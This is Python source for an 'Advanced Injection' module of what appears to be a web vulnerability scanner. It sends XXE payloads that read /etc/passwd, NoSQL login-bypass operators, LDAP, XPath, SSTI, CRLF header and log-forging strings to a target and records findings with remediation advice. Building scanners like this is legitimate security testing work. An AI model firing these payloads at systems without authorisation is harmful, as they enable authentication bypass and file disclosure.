#!/usr/bin/env python3
"""
Wolf Hunter - Advanced Injection Module
XXE, NoSQL injection, LDAP injection, SSTI (expanded), deserialization, SSRF payloads.
"""

import re
import requests
from datetime import datetime
from urllib.parse import urlparse, parse_qs, urlencode
from rich.console import Console
from rich.panel import Panel

console = Console()


class AdvancedInjection:
    """Test for XXE, NoSQL, LDAP, SSTI, and deserialization vulnerabilities."""

    def __init__(self, target, config, result_store, tool_executor):
        self.target = target
        self.config = config
        self.results = result_store
        self.executor = tool_executor
        self.findings = []
        self.target_info = config.get("target_info", {})
        self.url = self.target_info.get("url", target)
        self.session = requests.Session()
        self.session.verify = False
        self.session.headers.update({"User-Agent": "WolfHunter/1.0"})

    def run(self):
        console.print(Panel("[bold cyan]💣 Running Advanced Injection Testing[/]", border_style="cyan"))
        self._test_xxe()
        self._test_nosql_injection()
        self._test_ldap_injection()
        self._test_ssti_expanded()
        self._test_deserialization()
        self._test_xpath_injection()
        self._test_header_injection()
        self._test_log_injection()
        self.results.add_findings(self.findings)
        console.print(f"  [green]✓ Advanced injection testing complete: {len(self.findings)} finding(s)[/]")
        return self.findings

    def _add_finding(self, title, severity, description, evidence="", remediation="", owasp="A03:2021 - Injection", tool="AdvInjection", endpoint="", cvss=0.0, cve=""):
        self.findings.append({
            "title": title, "severity": severity, "description": description,
            "evidence": evidence, "remediation": remediation, "owasp_category": owasp,
            "tool_used": tool, "module": "AdvancedInjection", "cvss_score": cvss,
            "cve_id": cve, "endpoint": endpoint or self.url, "timestamp": datetime.now().isoformat(),
        })

    def _test_xxe(self):
        """Test for XML External Entity injection."""
        xxe_payloads = [
            ('<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><foo>&xxe;</foo>',
             "file:///etc/passwd"),
            ('<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/hostname">]><foo>&xxe;</foo>',
             "file:///etc/hostname"),
            ('<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "http://127.0.0.1:80">]><foo>&xxe;</foo>',
             "SSRF via XXE"),
        ]
        # Test on main URL and API endpoints
        test_urls = [self.url]
        api_eps = self.results.get_data("api_endpoints_detail", [])
        for ep in api_eps[:5]:
            test_urls.append(self.url + ep["path"])

        for test_url in test_urls[:5]:
            for payload, desc in xxe_payloads:
                try:
                    resp = self.session.post(test_url, data=payload, timeout=10,
                                              headers={"Content-Type": "application/xml"})
                    if resp.status_code == 200:
                        if "root:" in resp.text or "nobody:" in resp.text:
                            self._add_finding(
                                "XML External Entity (XXE) Injection", "critical",
                                f"XXE vulnerability allows reading local files via {desc}.",
                                evidence=f"URL: {test_url}\nPayload: {payload[:100]}\nResponse contains file content.",
                                remediation="Disable DTD processing. Use a JSON parser instead of XML. Set FEATURE_SECURE_PROCESSING.",
                                cvss=9.0, endpoint=test_url,
                            )
                            return
                except Exception:
                    continue

    def _test_nosql_injection(self):
        """Test for NoSQL injection (MongoDB-style)."""
        nosql_payloads = [
            {"$gt": ""},
            {"$ne": ""},
            {"$regex": ".*"},
            {"$where": "1==1"},
        ]
        forms = self.results.get_data("forms", [])
        login_pages = self.results.get_data("login_pages", [])

        # Test login forms
        test_urls = []
        for lp in (login_pages or [])[:3]:
            test_urls.append(lp if lp.startswith("http") else self.url + lp)

        for test_url in test_urls[:3]:
            try:
                # Test with JSON body
                for payload in nosql_payloads[:2]:
                    resp = self.session.post(test_url, timeout=10,
                                              json={"username": payload, "password": payload},
                                              headers={"Content-Type": "application/json"})
                    if resp.status_code == 200:
                        body = resp.text.lower()
                        if any(k in body for k in ["welcome", "dashboard", "logout", "profile", "admin"]):
                            self._add_finding(
                                "NoSQL Injection (Authentication Bypass)", "critical",
                                f"NoSQL injection bypassed authentication at {test_url}.",
                                evidence=f"Payload: {payload}\nURL: {test_url}",
                                remediation="Sanitize inputs. Use parameterized queries. Validate input types.",
                                cvss=9.5, endpoint=test_url,
                            )
                            return
            except Exception:
                continue

        # Test query parameters
        all_paths = self.results.get_data("all_paths", [])
        for path in all_paths[:10]:
            full_url = path if path.startswith("http") else self.url + path
            if "?" not in full_url:
                continue
            parsed = urlparse(full_url)
            params = parse_qs(parsed.query)
            for pname in params:
                try:
                    test_url = f"{parsed.scheme}://{parsed.netloc}{parsed.path}?{pname}[$ne]=invalid"
                    resp = self.session.get(test_url, timeout=10)
                    if resp.status_code == 200 and len(resp.text) > 100:
                        self._add_finding(
                            f"Potential NoSQL Injection on '{pname}'", "high",
                            f"NoSQL operator injection accepted on parameter '{pname}'.",
                            evidence=f"URL: {test_url}\nParameter: {pname}\nResponse length: {len(resp.text)}",
                            remediation="Sanitize all query parameters. Reject MongoDB operators in input.",
                            cvss=7.5, endpoint=test_url,
                        )
                        break
                except Exception:
                    continue

    def _test_ldap_injection(self):
        """Test for LDAP injection."""
        ldap_payloads = ["*", ")(cn=*)", "*)(&", "*)(objectClass=*", "admin)(&)"]
        forms = self.results.get_data("forms", [])
        login_forms = [f for f in forms if any(k in f["action"].lower() for k in ["login", "auth", "ldap", "search"])]

        for form in login_forms[:3]:
            for payload in ldap_payloads[:3]:
                data = {i["name"]: i.get("value", "test") for i in form["inputs"]}
                user_field = None
                for i in form["inputs"]:
                    if any(k in i["name"].lower() for k in ["user", "name", "login", "uid", "cn"]):
                        user_field = i["name"]
                        break
                if user_field:
                    data[user_field] = payload
                try:
                    if form["method"] == "POST":
                        resp = self.session.post(form["action"], data=data, timeout=10)
                    else:
                        resp = self.session.get(form["action"], params=data, timeout=10)
                    body = resp.text.lower()
                    if any(err in body for err in ["ldap", "invalid dn", "bad search filter", "javax.naming"]):
                        self._add_finding(
                            "LDAP Injection Detected", "high",
                            f"LDAP error triggered with payload '{payload}'.",
                            evidence=f"Form: {form['action']}\nPayload: {payload}",
                            remediation="Sanitize LDAP special characters. Use parameterized LDAP queries.",
                            cvss=7.5, endpoint=form["action"],
                        )
                        return
                except Exception:
                    continue

    def _test_ssti_expanded(self):
        """Expanded Server-Side Template Injection testing."""
        ssti_payloads = [
            ("{{7*7}}", "49", "Jinja2/Twig"),
            ("${7*7}", "49", "Freemarker/Mako"),
            ("<%= 7*7 %>", "49", "ERB/EJS"),
            ("#{7*7}", "49", "Ruby/Java EL"),
            ("{{7*'7'}}", "7777777", "Jinja2"),
            ("${T(java.lang.Runtime).getRuntime()}", "java.lang.Runtime", "Java SpEL"),
            ("{{config}}", "SECRET_KEY", "Flask config leak"),
            ("{{request.application.__globals__}}", "builtins", "Jinja2 RCE path"),
        ]

        # Test all parameters
        all_paths = self.results.get_data("all_paths", [])
        forms = self.results.get_data("forms", [])
        tested = 0

        for path in all_paths[:10]:
            full_url = path if path.startswith("http") else self.url + path
            if "?" not in full_url:
                continue
            parsed = urlparse(full_url)
            params = parse_qs(parsed.query)
            for pname in params:
                for payload, expected, engine in ssti_payloads[:5]:
                    try:
                        test_params = {k: v[0] if isinstance(v, list) else v for k, v in params.items()}
                        test_params[pname] = payload
                        test_url = f"{parsed.scheme}://{parsed.netloc}{parsed.path}?{urlencode(test_params)}"
                        resp = self.session.get(test_url, timeout=10)
                        if expected in resp.text:
                            self._add_finding(
                                f"SSTI Detected ({engine}): '{pname}'", "critical",
                                f"Server-Side Template Injection on parameter '{pname}'. Engine: {engine}.",
                                evidence=f"Payload: {payload}\nExpected: {expected}\nFound in response",
                                remediation="Never pass user input directly to template engines. Use sandboxed rendering.",
                                cvss=9.5, endpoint=test_url,
                            )
                            return
                    except Exception:
                        continue
                tested += 1
                if tested > 20:
                    return

    def _test_deserialization(self):
        """Test for insecure deserialization markers."""
        deser_indicators = [
            ("viewstate", "ASP.NET ViewState"),
            ("__VIEWSTATE", "ASP.NET ViewState"),
            ("rO0AB", "Java serialized object (Base64)"),
            ("aced0005", "Java serialized object (hex)"),
            ("O:8:", "PHP serialized object"),
            ("a:2:{", "PHP serialized array"),
        ]
        try:
            resp = self.session.get(self.url, timeout=10)
            for pattern, desc in deser_indicators:
                if pattern in resp.text:
                    self._add_finding(
                        f"Serialized Object Detected: {desc}", "medium",
                        f"Found {desc} in page source. May be vulnerable to deserialization attacks.",
                        evidence=f"Pattern: {pattern}\nType: {desc}",
                        remediation="Avoid deserializing untrusted data. Use integrity checks (HMAC) on serialized objects.",
                        owasp="A08:2021 - Software & Data Integrity Failures",
                        cvss=6.0,
                    )
        except Exception:
            pass

    def _test_xpath_injection(self):
        """Test for XPath injection."""
        xpath_payloads = ["' or '1'='1", "' or ''='", "1' or '1'='1", "admin' or '1'='1"]
        forms = self.results.get_data("forms", [])
        for form in forms[:5]:
            for inp in form["inputs"]:
                if inp["type"] in ("submit", "button", "hidden"):
                    continue
                for payload in xpath_payloads[:2]:
                    data = {i["name"]: i.get("value", "test") for i in form["inputs"]}
                    data[inp["name"]] = payload
                    try:
                        if form["method"] == "POST":
                            resp = self.session.post(form["action"], data=data, timeout=10)
                        else:
                            resp = self.session.get(form["action"], params=data, timeout=10)
                        body = resp.text.lower()
                        if any(err in body for err in ["xpath", "xmldocument", "xml.xpath", "invalid xpath"]):
                            self._add_finding(
                                f"XPath Injection on '{inp['name']}'", "high",
                                "XPath injection error triggered.",
                                evidence=f"Field: {inp['name']}\nPayload: {payload}",
                                remediation="Use parameterized XPath queries. Sanitize user input.",
                                cvss=7.5, endpoint=form["action"],
                            )
                            return
                    except Exception:
                        continue

    def _test_header_injection(self):
        """Test for HTTP header injection via user input."""
        payloads = [
            "%0d%0aX-Injected: WolfHunter",
            "\r\nX-Injected: WolfHunter",
            "%0aSet-Cookie: WolfHunter=true",
        ]
        all_paths = self.results.get_data("all_paths", [])
        for path in all_paths[:5]:
            full_url = path if path.startswith("http") else self.url + path
            if "?" not in full_url:
                continue
            parsed = urlparse(full_url)
            params = parse_qs(parsed.query)
            for pname in params:
                for payload in payloads:
                    try:
                        test_params = {k: v[0] if isinstance(v, list) else v for k, v in params.items()}
                        test_params[pname] = "value" + payload
                        test_url = f"{parsed.scheme}://{parsed.netloc}{parsed.path}?{urlencode(test_params)}"
                        resp = self.session.get(test_url, timeout=10, allow_redirects=False)
                        if "x-injected" in str(resp.headers).lower() or "wolfhunter" in str(resp.headers).lower():
                            self._add_finding(
                                f"HTTP Header Injection on '{pname}'", "high",
                                "HTTP header injection allows injecting arbitrary response headers.",
                                evidence=f"Parameter: {pname}\nPayload injected header visible in response",
                                remediation="Strip CR/LF characters from all user input used in HTTP responses.",
                                cvss=6.5, endpoint=test_url,
                            )
                            return
                    except Exception:
                        continue

    def _test_log_injection(self):
        """Test for log injection/forging."""
        log_payloads = [
            "admin%0a[SUCCESS] User admin logged in",
            "test\nINFO: Authorization granted for admin",
        ]
        forms = self.results.get_data("forms", [])
        login_forms = [f for f in forms if any(k in f["action"].lower() for k in ["login", "auth", "log"])]
        for form in login_forms[:2]:
            for payload in log_payloads:
                data = {i["name"]: i.get("value", "test") for i in form["inputs"]}
                user_field = None
                for i in form["inputs"]:
                    if any(k in i["name"].lower() for k in ["user", "name", "login"]):
                        user_field = i["name"]
                        break
                if user_field:
                    data[user_field] = payload
                    try:
                        self.session.post(form["action"], data=data, timeout=10)
                        # We can't verify server-side logs, but report the risk
                        self._add_finding(
                            "Potential Log Injection / Log Forging", "low",
                            "Login form may be susceptible to log injection via newline characters in username.",
                            evidence=f"Payload sent: {payload[:60]}",
                            remediation="Sanitize newline characters from all logged user input.",
                            owasp="A09:2021 - Security Logging & Monitoring Failures", cvss=3.0,
                            endpoint=form["action"],
                        )
                        return
                    except Exception:
                        continue
